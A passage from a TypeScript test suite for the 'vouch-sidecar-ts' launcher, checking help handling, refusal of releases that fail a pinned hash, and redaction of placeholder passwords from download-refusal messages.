      expect(result.stdout.startsWith('usage: vouch-sidecar-ts')).toBe(true);
    });

    it('hands --help to an installed binary', async () => {
      const dir = tmp('vsl-cli-help-bin-');
      const out = path.join(dir, 'args');
      const binary = fakeBinary(dir, `printf '%s\\n' "$@" > ${out}; exit 2`);
      const result = await run(['--help'], { PATH: '', HOME: dir, [BINARY_ENV]: binary });
      expect(result.status).toBe(2);
      expect(fs.readFileSync(out, 'utf8')).toBe('--help\n');
    });

    it.skipIf(!(SIDECAR_VERSION in loadPinnedHashes()))(
      'refuses a release that does not match the pinned hash of the default version',
      async () => {
        const home = tmp('vsl-cli-pin-');
        const server = await releaseServer(release({ asset }));
        const result = await run(['--did', 'did:web:a.example'], { PATH: '', HOME: home, [RELEASES_ENV]: server.base });
        expect(result.status).toBe(127);
        expect(result.stderr).toContain('pinned');
        expect(nothingInstalled(home)).toBe(true);
      }
    );
  });
});

describe('help', () => {
  it('asks for help only before a --', () => {
    expect(wantsHelp(['--help'])).toBe(true);
    expect(wantsHelp(['--did', 'did:web:a.example', '-h'])).toBe(true);
    expect(wantsHelp(['--', '--help'])).toBe(false);
    expect(wantsHelp(['--did', 'did:web:a.example'])).toBe(false);
    expect(wantsHelp(['--helpful'])).toBe(false);
  });

  it('names the version it would download and how to turn the download off', () => {
    const text = launcherHelp({ HOME: '/home/someone' });
    expect(text).toContain(`sidecar-v${SIDECAR_VERSION}`);
    expect(text).toContain(NO_DOWNLOAD_ENV);
    expect(text).toContain(path.join('/home/someone', '.vouch', 'bin'));
  });
});

describe('DownloadRefusedError', () => {
  it('is a BinaryNotFoundError, so the command exits 127 on it', () => {
    expect(new DownloadRefusedError('x')).toBeInstanceOf(BinaryNotFoundError);
  });
});

describe('an address with a password', () => {
  it('is not repeated in a refusal', async () => {
    for (const base of [
      'https://agent:made-up-password@127.0.0.1:1/releases',
      'http://agent:made-up-password@mirror.invalid/releases',
      'https://127.0.0.1:1/releases?key=made-up-password',
      // A password with a mark in it that ends the name of a host.
      'https://agent:x/made-up-password@mirror.invalid/releases',
      'https://agent:x?made-up-password@mirror.invalid/releases',
      'https://agent:x#made-up-password@mirror.invalid/releases',
      'https:agent:made-up-password@mirror.invalid/releases',
      'https:/agent:made-up-password@mirror.invalid/releases',
      'made-up-password@mirror.invalid/releases',
    ]) {
      // Pin this version's binary, as a released package does, so the address is what gets refused.
      const refused = await downloadSidecarBinary(downloadEnv(tmp('vsl-pass-'), base), linux()).then(
        () => undefined,
        (error: Error) => error
      );
      expect(refused).toBeInstanceOf(DownloadRefusedError);
      expect(refused!.message).not.toContain('made-up');
      if (base.includes('@')) {
        expect(refused!.message).toContain('no user name and no password');
        expect(refused!.message).not.toMatch(/agent|mirror/);
      } else {
        expect(refused!.message).toContain('?...');
      }
    }
  });
});
